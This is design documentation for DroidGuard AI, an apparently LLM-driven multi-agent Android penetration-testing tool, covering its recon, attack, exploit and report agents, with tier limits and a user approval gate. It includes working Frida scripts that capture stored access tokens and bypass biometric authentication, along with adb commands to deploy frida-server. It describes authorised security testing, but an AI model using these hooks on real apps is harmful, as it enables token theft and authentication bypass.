# Agents

Detailed specifications for DroidGuard AI v2.0's specialized security testing agents.

## Table of Contents

- [Agent Architecture](#agent-architecture)
- [Agent Lifecycle](#agent-lifecycle)
- [Recon Agent](#recon-agent)
- [Attack Agent](#attack-agent)
- [Exploit Agent](#exploit-agent)
- [Report Agent](#report-agent)
- [Agent Communication](#agent-communication)
- [LLM Integration](#llm-integration)
- [Tool Usage](#tool-usage)

## Agent Architecture

### Multi-Agent System

DroidGuard AI uses a **sequential multi-agent architecture** where specialized agents work autonomously on specific phases of security testing:

```
RECON → ATTACK → DECISION GATE → EXPLOIT → REPORT
```

Each agent:
- Has specific expertise and tools
- Makes autonomous decisions within its domain
- Passes context to the next agent via handoffs
- Uses LLM for intelligent analysis and decision-making
- Emits real-time progress events

### Agent Types

| Agent | Purpose | Input | Output |
|-------|---------|-------|--------|
| **Recon** | Attack surface mapping | APK file | Attack surface document |
| **Attack** | Vulnerability detection | Attack surface | List of findings |
| **Exploit** | PoC generation | Approved findings | Exploitation evidence |
| **Report** | Report generation | All findings | Multi-format reports |

### Base Agent Class

All agents inherit from `BaseAgent`:

```python
class BaseAgent(ABC):
    def __init__(
        self,
        agent_type: AgentType,
        scan_id: UUID,
        config: AgentConfig,
        llm_client: LLMClient,
        memory_manager: MemoryManager,
        tool_router: ToolRouter,
        event_emitter: EventEmitter
    ):
        # Common agent infrastructure
        ...

    @abstractmethod
    async def _execute(self) -> AgentResult:
        # Agent-specific implementation
        pass
```

### Agent Status

```python
class AgentStatus(Enum):
    IDLE = "idle"
    INITIALIZING = "initializing"
    RUNNING = "running"
    WAITING_USER = "waiting_user"
    PAUSED = "paused"
    COMPLETED = "completed"
    FAILED = "failed"
```

## Agent Lifecycle

```mermaid
stateDiagram-v2
    [*] --> Idle
    Idle --> Initializing: Create & Initialize
    Initializing --> Running: Load Context

    Running --> Thinking: LLM Query
    Thinking --> ToolExecution: Decision
    ToolExecution --> Running: Result

    Running --> HandoffPending: Complete
    HandoffPending --> Idle: Next Agent

    Running --> Error: Exception
    Error --> Failed: Retries Exhausted
    Error --> Running: Retry

    HandoffPending --> Completed: Final Agent
    Failed --> [*]
    Completed --> [*]
```

### Lifecycle Phases

1. **Initialization**: Load scan context, configure tools
2. **Execution**: Execute agent-specific tasks
3. **LLM Thinking**: Query LLM for analysis and decisions
4. **Tool Execution**: Use MCP tools to perform actions
5. **Progress Reporting**: Emit WebSocket events
6. **Handoff**: Pass context to next agent
7. **Completion**: Return results to orchestrator

## Recon Agent

**Purpose**: Map attack surface and identify entry points for testing.

### Responsibilities

- Extract and analyze APK
- Parse AndroidManifest.xml
- Perform static code analysis
- Fingerprint technologies and frameworks
- Discover API endpoints
- Analyze native binaries (optional)
- Build prioritized attack surface document

### Execution Steps

#### 1. Extract APK (5%)
```python
await self._extract_apk()
```
- Uses `apktool` MCP wrapper to decode APK
- Extracts: AndroidManifest.xml, resources, smali code, native libraries
- Validates extraction success

#### 2. Analyze Manifest (15%)
```python
await self._analyze_manifest()
```
- Parses AndroidManifest.xml
- Identifies:
  - Exported components (activities, services, receivers, providers)
  - Permissions (especially dangerous permissions)
  - Deep links / URL schemes
  - Backup settings
  - Debuggable flag
- Assesses risk level for each component

#### 3. Run Static Analysis (25%)
```python
await self._run_static_analysis()
```
- Uses `semgrep` for pattern-based code scanning
- Detects:
  - Hardcoded secrets (API keys, passwords)
  - SQL injection patterns
  - Path traversal vulnerabilities
  - Insecure cryptography usage
- Creates finding candidates

#### 4. Analyze Code (35%)
```python
await self._analyze_code()
```
- Uses `jadx` to decompile to Java
- LLM analyzes critical components
- Identifies:
  - Authentication/authorization logic
  - Data storage mechanisms
  - Network communication patterns
  - Custom security implementations

#### 5. Fingerprint Technologies (50%)
```python
await self._fingerprint_technologies()
```
- Detects frameworks and libraries:
  - React Native, Flutter, Cordova
  - OkHttp, Retrofit, Volley
  - SQLite, Realm, Room
  - Firebase, AWS Amplify
- Identifies security implications of each

#### 6. Discover APIs (65%)
```python
await self._discover_apis()
```
- Extracts API endpoints from:
  - String resources
  - Network code
  - Hardcoded URLs
- Parses endpoint patterns:
  - HTTP methods
  - Parameters
  - Authentication requirements

#### 7. Analyze Binaries (80%)
```python
await self._analyze_binaries()
```
- If native libraries exist and binary analysis enabled:
  - Uses Ghidra MCP adapter
  - Identifies native functions
  - Detects anti-tampering mechanisms
  - Finds potential native vulnerabilities

#### 8. Build Attack Surface (90%)
```python
await self._build_attack_surface()
```
- Aggregates all reconnaissance data
- Creates `AttackSurfaceDocument` with:
  - All exported components
  - All identified technologies
  - All discovered APIs
  - All potential entry points

#### 9. Prioritize Targets (100%)
```python
await self._prioritize_targets()
```
- LLM analyzes attack surface
- Prioritizes targets by:
  - Severity of potential impact
  - Ease of exploitation
  - Relevance to selected categories
- Suggests tests to run
- Suggests tests to skip

### Output: Attack Surface Document

```python
@dataclass
class AttackSurfaceDocument:
    package_name: str
    version_name: str
    version_code: int

    # Manifest analysis
    exported_components: List[ExportedComponent]
    permissions: List[str]
    dangerous_permissions: List[str]
    deep_links: List[Dict]

    # Code analysis
    technologies: List[Technology]
    hardcoded_secrets: List[Dict]
    api_endpoints: List[APIEndpoint]

    # Binary analysis
    native_libraries: List[Dict]

    # Priority targets
    high_value_targets: List[Dict]
    attack_vectors: List[Dict]

    # Recommendations
    suggested_tests: List[str]
    skip_tests: List[str]
```

### Tools Used

| Tool | Purpose |
|------|---------|
| APKTool | APK decoding |
| JADX | Java decompilation |
| Semgrep | Static code analysis |
| Ghidra | Binary analysis (optional) |

### LLM Prompts

- **Technology Fingerprinting**: Analyze dependencies to identify frameworks
- **Attack Surface Prioritization**: Rank components by exploitation potential
- **Test Selection**: Choose relevant tests based on attack surface

---

## Attack Agent

**Purpose**: Detect vulnerabilities through dynamic and static testing.

### Responsibilities

- Execute category-specific tests
- Detect vulnerabilities
- Assess exploitability
- Generate detailed findings
- Prepare for user decision gate

### Test Categories

DroidGuard tests 8 vulnerability categories based on OWASP MASVS:

#### 1. STORAGE (Data Storage)
- Insecure SharedPreferences
- World-readable files
- Unencrypted databases
- External storage leakage
- Insecure keystore usage

#### 2. PLATFORM (Android Platform)
- Insecure IPC
- Intent injection
- Content provider leakage
- Broadcast injection
- WebView vulnerabilities

#### 3. NETWORK (Network Communication)
- SSL/TLS configuration
- Certificate pinning bypass
- Cleartext traffic
- Weak ciphers
- MITM vulnerabilities

#### 4. CRYPTO (Cryptography)
- Weak algorithms (MD5, SHA1, DES)
- ECB mode usage
- Hardcoded keys
- Insufficient key strength
- Insecure random number generation

#### 5. AUTH (Authentication & Authorization)
- Biometric bypass
- PIN/password weakness
- Session management flaws
- OAuth misconfigurations
- Insecure credential storage

#### 6. CODE (Code Quality & Injection)
- SQL injection
- Path traversal
- Command injection
- XSS in WebViews
- Insecure deserialization

#### 7. API (API Security)
- Missing authentication
- Broken authorization
- Mass assignment
- Rate limiting bypass
- API endpoint enumeration

#### 8. RESILIENCE (Reverse Engineering)
- Root detection bypass
- Debugger detection bypass
- Frida detection bypass
- Anti-tampering bypass
- Code obfuscation analysis

### Execution Flow

```mermaid
flowchart TD
    Start([Attack Agent Starts]) --> GetTargets[Get Attack Surface]
    GetTargets --> SelectTests[Select Tests for Categories]

    SelectTests --> Storage{STORAGE<br/>enabled?}
    Storage -->|Yes| TestStorage[Test Storage]
    Storage -->|No| Platform

    TestStorage --> Platform{PLATFORM<br/>enabled?}
    Platform -->|Yes| TestPlatform[Test Platform]
    Platform -->|No| Network

    TestPlatform --> Network{NETWORK<br/>enabled?}
    Network -->|Yes| TestNetwork[Test Network]
    Network -->|No| Crypto

    TestNetwork --> Crypto{CRYPTO<br/>enabled?}
    Crypto -->|Yes| TestCrypto[Test Crypto]
    Crypto -->|No| Auth

    TestCrypto --> Auth{AUTH<br/>enabled?}
    Auth -->|Yes| TestAuth[Test Auth]
    Auth -->|No| Code

    TestAuth --> Code{CODE<br/>enabled?}
    Code -->|Yes| TestCode[Test Code]
    Code -->|No| API

    TestCode --> API{API<br/>enabled?}
    API -->|Yes| TestAPI[Test API]
    API -->|No| Resilience

    TestAPI --> Resilience{RESILIENCE<br/>enabled?}
    Resilience -->|Yes| TestResilience[Test Resilience]
    Resilience -->|No| Dedup

    TestResilience --> Dedup[Deduplicate Findings]
    Dedup --> Assess[Assess Exploitability]
    Assess --> Handoff[Handoff to Decision Gate]
    Handoff --> End([Complete])
```

### Test Execution Process

For each category:

1. **Get Test List**: LLM selects relevant tests based on attack surface
2. **Execute Tests**: Run tests sequentially with progress updates
3. **Detect Vulnerabilities**: Analyze results for security issues
4. **Generate Finding**: Create structured finding document
5. **Assess Severity**: Calculate CVSS score
6. **Determine Tier**: Classify exploitation tier (0-4)

### Finding Structure

```python
@dataclass
class Finding:
    id: UUID
    scan_id: UUID
    title: str
    description: str
    severity: FindingSeverity  # critical, high, medium, low, info
    category: str  # STORAGE, NETWORK, etc.

    # Technical details
    affected_component: str
    evidence: Dict[str, Any]
    cvss_score: float

    # Exploitation
    exploitability: str  # easy, medium, hard
    exploit_tier: int  # 0-4

    # Walkthroughs
    detection_walkthrough: str
    exploitation_walkthrough: Optional[str]
    remediation: str

    # Decision
    user_decision: Optional[ExploitDecision]
    status: FindingStatus
```

### Exploit Tiers

| Tier | Description | Example | Action |
|------|-------------|---------|--------|
| **0** | Detection only | Informational finding | No PoC |
| **1** | Safe, read-only | View insecure data | Simple PoC |
| **2** | Moderate impact | Extract user data | Simple PoC |
| **3** | High impact | Modify app behavior | Offline guide only |
| **4** | Critical impact | Full account takeover | Offline guide only |

### Tools Used

| Tool | Purpose |
|------|---------|
| Frida | Runtime instrumentation |
| MobSF | Advanced static analysis |
| Nuclei | API fuzzing |
| ADB | Device interaction |
| Android Dynamic | App interaction |

### LLM Prompts

- **Test Selection**: Choose relevant tests for detected technologies
- **Result Analysis**: Determine if test result indicates vulnerability
- **Severity Assessment**: Calculate CVSS score and severity
- **Remediation**: Generate fix recommendations

---

## Exploit Agent

**Purpose**: Generate proof-of-concepts and exploitation guides for approved findings.

### Responsibilities

- Receive user-approved findings
- Generate safe PoCs for tier 1-2
- Generate offline guides for tier 3-4
- Collect exploitation evidence
- Validate PoC effectiveness

### Execution Flow

```mermaid
flowchart TD
    Start([Exploit Agent Starts]) --> GetDecisions[Get Approved Findings]
    GetDecisions --> Filter[Filter by User Decision]

    Filter --> NextFinding{More<br/>Findings?}
    NextFinding -->|No| Handoff[Handoff to Report Agent]
    NextFinding -->|Yes| CheckDecision{User<br/>Decision?}

    CheckDecision -->|skip| NextFinding
    CheckDecision -->|simple_poc| CheckTier{Tier <= 2?}
    CheckDecision -->|offline_guide| GenerateGuide[Generate Offline Guide]

    CheckTier -->|Yes| GeneratePoC[Generate Simple PoC]
    CheckTier -->|No| Enforce[Enforce Tier Limits]

    GeneratePoC --> ExecutePoC[Execute PoC]
    ExecutePoC --> ValidatePoC{PoC<br/>Successful?}
    ValidatePoC -->|Yes| Collect[Collect Evidence]
    ValidatePoC -->|No| Log[Log Failure]

    Collect --> NextFinding
    Log --> NextFinding

    GenerateGuide --> StoreGuide[Store Guide]
    StoreGuide --> NextFinding

    Enforce --> NextFinding

    Handoff --> End([Complete])
```

### PoC Generation (Tier 1-2)

For approved tier 1-2 findings:

1. **Analyze Finding**: LLM reviews finding details and evidence
2. **Generate Script**: Create Frida/Python script for safe exploitation
3. **Execute PoC**: Run script in controlled environment
4. **Validate Results**: Confirm vulnerability is exploitable
5. **Collect Evidence**: Screenshots, logs, data extraction
6. **Store Artifacts**: Save PoC script and evidence

**Example: Insecure Storage PoC**
```javascript
// Frida script generated by Exploit Agent
Java.perform(function() {
    var SharedPrefs = Java.use('android.app.SharedPreferencesImpl');

    SharedPrefs.getString.overload('java.lang.String', 'java.lang.String').implementation = function(key, defValue) {
        var value = this.getString(key, defValue);

        if (key === "access_token" || key === "refresh_token") {
            console.log("[!] Found sensitive token: " + key + " = " + value);

            // Save to evidence file
            send({
                type: "evidence",
                finding_id: "aa0e8400-e29b-41d4-a716-446655440000",
                key: key,
                value: value
            });
        }

        return value;
    };
});
```

### Offline Guide Generation (Tier 3-4)

For tier 3-4 findings (too dangerous for automated exploitation):

1. **Analyze Finding**: LLM reviews exploitation requirements
2. **Generate Guide**: Step-by-step manual exploitation guide
3. **Include Prerequisites**: Tools, setup, environment needed
4. **Add Safety Warnings**: Risks and legal considerations
5. **Provide Examples**: Sample commands and expected outputs

**Example: Authentication Bypass Offline Guide**
```markdown
# Offline Exploitation Guide: Authentication Bypass

**Finding ID**: bb0e8400-e29b-41d4-a716-446655440001
**Severity**: CRITICAL (CVSS 9.2)
**Tier**: 4 (Critical Impact)

## ⚠️ Warning

This exploitation could result in:
- Full account takeover
- Access to all user data
- Modification of server-side data

**Only perform in authorized penetration testing environments.**

## Prerequisites

- Rooted Android device
- Frida 16.1+
- Burp Suite Professional
- Target app installed

## Step 1: Set Up Interception

```bash
# Start Frida server on device
adb push frida-server /data/local/tmp/
adb shell chmod 755 /data/local/tmp/frida-server
adb shell /data/local/tmp/frida-server &

# Configure Burp proxy
adb shell settings put global http_proxy localhost:8080
```

## Step 2: Bypass Biometric Check

Create `bypass_biometric.js`:

```javascript
Java.perform(function() {
    var BiometricPrompt = Java.use('androidx.biometric.BiometricPrompt');

    BiometricPrompt.authenticate.overload(
        'androidx.biometric.BiometricPrompt$PromptInfo'
    ).implementation = function(promptInfo) {
        console.log('[*] Bypassing biometric authentication');

        // Simulate successful authentication
        this.onAuthenticationSucceeded.implementation = function(result) {
            console.log('[+] Biometric bypass successful');
            this.onAuthenticationSucceeded(result);
        };

        return this.authenticate(promptInfo);
    };
});
```

## Step 3: Execute Attack

```bash
frida -U -f com.example.app -l bypass_biometric.js --no-pause
```

## Expected Results

If successful:
- Biometric prompt bypassed
- Access granted without valid biometric
- Session token obtained

## Evidence Collection

Capture:
- Burp traffic showing session token
- Screenshot of bypassed biometric
- Logcat showing bypass execution

## Remediation

Implement server-side biometric verification...
```

### Safety Enforcement

```python
# Tier enforcement in Exploit Agent
MAX_AUTO_TIER = 2

if finding.exploit_tier > MAX_AUTO_TIER:
    if finding.user_decision == "simple_poc":
        # User requested PoC but tier too high
        logger.warning(f"Cannot generate PoC for tier {finding.exploit_tier}")
        finding.exploitation_walkthrough = "(Offline guide only - tier too high)"
        finding.user_decision = "offline_guide"
```

### Tools Used

| Tool | Purpose |
|------|---------|
| Frida | Runtime exploitation |
| Python | PoC scripting |
| ADB | Device control |
| Android Dynamic | App interaction |

### LLM Prompts

- **PoC Generation**: Create safe exploitation script
- **Guide Generation**: Write step-by-step exploitation guide
- **Evidence Analysis**: Interpret PoC results

---

## Report Agent

**Purpose**: Generate comprehensive security reports in multiple formats.

### Responsibilities

- Aggregate all findings
- Generate executive summary (LLM)
- Create remediation plan (LLM)
- Export to multiple formats
- Include all evidence and PoCs

### Report Sections

1. **Executive Summary** (LLM-generated)
   - Overall risk assessment
   - Key vulnerabilities
   - Business impact
   - Priority recommendations

2. **Scan Metadata**
   - APK details
   - Scan configuration
   - Execution timeline
   - Agent performance metrics

3. **Findings Summary**
   - Statistics by severity
   - Statistics by category
   - Exploitability breakdown

4. **Detailed Findings**
   - Full finding details
   - Evidence artifacts
   - PoC scripts
   - Remediation steps

5. **Remediation Plan** (LLM-generated)
   - Prioritized action items
   - Implementation timeline
   - Resource requirements
   - Validation steps

6. **Appendices**
   - Attack surface document
   - Tool outputs
   - Raw logs
   - Glossary

### Export Formats

#### 1. Markdown

```markdown
# Security Assessment Report

**Application**: com.example.app v1.0.0
**Scan Date**: 2024-01-27
**Duration**: 32 minutes

## Executive Summary

Overall Risk: **HIGH**

The application exhibits multiple high-severity vulnerabilities...

## Findings Summary

| Severity | Count | Percentage |
|----------|-------|------------|
| Critical | 2     | 16.7%      |
| High     | 5     | 41.7%      |
| Medium   | 3     | 25.0%      |
| Low      | 2     | 16.7%      |

## Detailed Findings

### Finding 1: Insecure Data Storage

**Severity**: HIGH
**CVSS Score**: 7.5
**Category**: STORAGE

...
```

#### 2. HTML

- Professional styling
- Interactive sections
- Embedded evidence (screenshots, logs)
- Syntax-highlighted code
- Responsive design

#### 3. PDF

- Generated from HTML using WeasyPrint
- Professional layout
- Company branding (configurable)
- Page numbers and TOC

#### 4. JSON

```json
{
  "scan_id": "990e8400-e29b-41d4-a716-446655440000",
  "apk": {
    "package_name": "com.example.app",
    "version": "1.0.0"
  },
  "findings": [
    {
      "id": "aa0e8400-e29b-41d4-a716-446655440000",
      "title": "Insecure Data Storage",
      "severity": "high",
      "cvss_score": 7.5,
      ...
    }
  ],
  "statistics": {
    "total_findings": 12,
    "by_severity": {
      "critical": 2,
      "high": 5,
      "medium": 3,
      "low": 2
    }
  }
}
```

### LLM Prompts

- **Executive Summary**: Synthesize findings into business-focused summary
- **Remediation Plan**: Create prioritized action plan
- **Risk Assessment**: Evaluate overall application security posture

---

## Agent Communication

### Handoff Mechanism

Agents communicate via `Handoff` objects:

```python
@dataclass
class Handoff:
    from_agent: AgentType
    to_agent: AgentType
    scan_id: UUID
    priority: str  # high, medium, low
    context: Dict[str, Any]
    findings: List[Any]
    suggestions: List[str]
    confidence: float
    reasoning: str
```

### Example Handoff: Recon → Attack

```python
handoff = Handoff(
    from_agent=AgentType.RECON,
    to_agent=AgentType.ATTACK,
    scan_id=scan_id,
    priority="high",
    context={
        "attack_surface": attack_surface,
        "high_value_targets": [
            {
                "component": "com.example.app.MainActivity",
                "type": "activity",
                "exported": True,
                "deep_links": ["example://payment"],
                "risk": "high"
            }
        ],
        "technologies": {
            "OkHttp": "4.9.0",
            "Room": "2.4.0",
            "Firebase": "20.1.0"
        }
    },
    findings=[],  # Recon doesn't generate findings
    suggestions=[
        "Test deep link handler for injection",
        "Check Room database encryption",
        "Test Firebase authentication bypass"
    ],
    confidence=0.85,
    reasoning="Identified exported activity with deep link handlers and sensitive data storage"
)
```

### Example Handoff: Attack → Exploit

```python
handoff = Handoff(
    from_agent=AgentType.ATTACK,
    to_agent=AgentType.EXPLOIT,
    scan_id=scan_id,
    priority="high",
    context={
        "total_findings": 12,
        "approved_findings": 8,
        "user_decisions": {
            "aa0e8400": "simple_poc",
            "bb0e8400": "offline_guide",
            "cc0e8400": "skip"
        }
    },
    findings=[
        # List of Finding objects
    ],
    suggestions=[
        "Focus on tier 1-2 findings first",
        "Use Frida for runtime manipulation",
        "Collect comprehensive evidence"
    ],
    confidence=0.92,
    reasoning="User approved 8/12 findings for exploitation. Mix of tier 1-2 (PoC) and tier 3-4 (guides)."
)
```

## LLM Integration

### Prompt Templates

All agents use structured prompts from `prompts/` directory:

```
prompts/
├── recon/
│   ├── fingerprint_tech.txt
│   ├── prioritize_targets.txt
│   └── select_tests.txt
├── attack/
│   ├── analyze_result.txt
│   ├── assess_severity.txt
│   └── generate_remediation.txt
├── exploit/
│   ├── generate_poc.txt
│   └── generate_guide.txt
└── report/
    ├── executive_summary.txt
    └── remediation_plan.txt
```

### Example Prompt: Attack Agent - Assess Severity

```
You are a security expert assessing the severity of a mobile app vulnerability.

**Context:**
- Application: {{package_name}}
- Android Version: {{android_version}}
- Finding Category: {{category}}

**Vulnerability Details:**
{{description}}

**Evidence:**
{{evidence}}

**Task:**
Assess the severity using CVSS v3.1 scoring.

Consider:
1. Attack Vector (Network, Adjacent, Local, Physical)
2. Attack Complexity (Low, High)
3. Privileges Required (None, Low, High)
4. User Interaction (None, Required)
5. Scope (Unchanged, Changed)
6. Confidentiality Impact (None, Low, High)
7. Integrity Impact (None, Low, High)
8. Availability Impact (None, Low, High)

**Response Format (JSON):**
{
  "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
  "cvss_score": 9.1,
  "severity": "critical",
  "reasoning": "Explanation of score..."
}
```

### Token Management

- **Context Window**: 8192 tokens (configurable)
- **Summarization**: Older context summarized to fit budget
- **Priority**: Recent context > summaries > background

## Tool Usage

### MCP Tool Router

All agents access security tools via unified `ToolRouter`:

```python
# Recon Agent using APKTool
result = await self.tools.call("apktool", "decode", {
    "apk_path": self.apk_path,
    "output_dir": "/tmp/decoded"
})

# Attack Agent using Frida
result = await self.tools.call("frida", "spawn", {
    "package_name": "com.example.app"
})

pid = result["pid"]

result = await self.tools.call("frida", "run_script", {
    "pid": pid,
    "script": frida_script_content
})

# Exploit Agent using Android Dynamic
result = await self.tools.call("android_dynamic", "tap_element", {
    "x": 100,
    "y": 200
})
```

### Tool Availability by Agent

| Tool | Recon | Attack | Exploit | Report |
|------|-------|--------|---------|--------|
| APKTool | ✅ | ❌ | ❌ | ❌ |
| JADX | ✅ | ❌ | ❌ | ❌ |
| Semgrep | ✅ | ❌ | ❌ | ❌ |
| Ghidra | ✅ | ❌ | ❌ | ❌ |
| Frida | ❌ | ✅ | ✅ | ❌ |
| MobSF | ✅ | ✅ | ❌ | ❌ |
| Nuclei | ❌ | ✅ | ❌ | ❌ |
| ADB | ❌ | ✅ | ✅ | ❌ |
| Android Dynamic | ❌ | ✅ | ✅ | ❌ |

---

**Next**: [Configuration](CONFIGURATION.md) - All configuration options
